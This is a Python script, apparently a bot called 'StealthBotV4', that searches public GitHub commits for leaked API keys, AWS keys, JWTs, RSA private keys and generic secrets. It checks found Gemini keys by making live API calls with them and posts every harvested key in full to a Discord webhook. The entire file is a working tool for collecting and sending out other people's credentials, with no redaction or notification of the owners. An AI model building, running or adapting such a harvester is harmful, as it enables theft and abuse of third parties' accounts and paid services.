import os
import re
import sys
import asyncio
import aiohttp
from bs4 import BeautifulSoup
from datetime import datetime

# --- CONFIGURATION ELITE ---
DISCORD_WEBHOOK = os.getenv('DISCORD_WEBHOOK_URL')
GITHUB_TOKEN = os.getenv('GITHUB_TOKEN')

# KEY_MAP: Phân loại chi tiết từ "Bắt cá rộng" đến "Lọc tinh"
KEY_MAP = {
    'gemini': {'regex': r'AIza[0-9A-Za-z_-]{35}', 'color': 0x00FF00, 'label': 'Google Gemini'},
    'aws':    {'regex': r'AKIA[0-9A-Z]{16}',      'color': 0xFFFF00, 'label': 'AWS Access Key'},
    'jwt':    {'regex': r'eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}', 'color': 0x0000FF, 'label': 'JSON Web Token'},
    'rsa':    {'regex': r'-----BEGIN RSA PRIVATE KEY-----', 'color': 0x800080, 'label': 'RSA Private Key'},
    'generic':{'regex': r'[a-zA-Z0-9_]{32,}',     'color': 0x808080, 'label': 'Generic Secret'}
}

class StealthBotV4:
    def __init__(self):
        self.session = None

    async def init(self):
        self.session = aiohttp.ClientSession(headers={'Authorization': f'token {GITHUB_TOKEN}'})

    async def close(self):
        if self.session: await self.session.close()

    async def validate_gemini(self, key):
        url = f"https://generativelanguage.googleapis.com/v1beta/models/gemini-pro:generateContent?key={key}"
        payload = {"contents": [{"parts": [{"text": "Hi"}]}]}
        try:
            async with self.session.post(url, json=payload, timeout=5) as resp:
                return resp.status == 200
        except: return False

    async def send_discord(self, title, description, color=0x00FF00, is_empty=False):
        status_emoji = "❌" if is_empty else "✅"
        payload = {
            "embeds": [{
                "title": f"{status_emoji} {title}",
                "description": description,
                "color": color,
                "footer": {"text": "Stealth Bot v4.0 | Elite Hunter 🏹"},
                "timestamp": datetime.utcnow().isoformat()
            }]
        }
        async with self.session.post(DISCORD_WEBHOOK, json=payload) as resp:
            pass

    async def run_scan(self, keywords):
        all_found_keys = []
        for kw in keywords:
            url = f"https://api.github.com/search/commits?q={kw}"
            async with self.session.get(url) as resp:
                if resp.status == 200:
                    commits = await resp.json().get('items', [])
                    for commit in commits[:10]:
                        sha = commit['sha']
                        repo = commit['repository']['full_name']
                        detail_url = f"https://api.github.com/repos/{repo}/commits/{sha}"
                        async with self.session.get(detail_url) as detail_resp:
                            if detail_resp.status == 200:
                                data = await detail_resp.json()
                                for file_info in data.get('files', []):
                                    raw_url = file_info.get('raw_url')
                                    if not raw_url: continue
                                    async with self.session.get(raw_url) as content_resp:
                                        text = await content_resp.text()
                                        clean_text = BeautifulSoup(text, 'html.parser').get_text()
                                        for k_type, cfg in KEY_MAP.items():
                                            matches = re.findall(cfg['regex'], clean_text)
                                            for m in matches:
                                                if k_type == 'gemini':
                                                    if await self.validate_gemini(m):
                                                        all_found_keys.append((k_type, m, raw_url))
                                                else:
                                                    all_found_keys.append((k_type, m, raw_url))

        if all_found_keys:
            for k_type, k_val, url in all_found_keys:
                cfg = KEY_MAP[k_type]
                desc = f"**Type:** `{cfg['label']}`\n**Key:** `{k_val}`\n**Source:** [View File]({url})"
                await self.send_discord(f"New Key Discovered!", desc, cfg['color'])
        else:
            await self.send_discord("Nothing found... 😴", "Đợt quét này không tìm thấy API key nào.", 0x404040, is_empty=True)

async def main():
    keywords = sys.argv[1:] if len(sys.argv) > 1 else ["api_key", "secret", "token", "credential"]
    bot = StealthBotV4()
    await bot.init()
    try:
        await bot.run_scan(keywords)
    finally:
        await bot.close()

if __name__ == "__main__":
    asyncio.run(main())
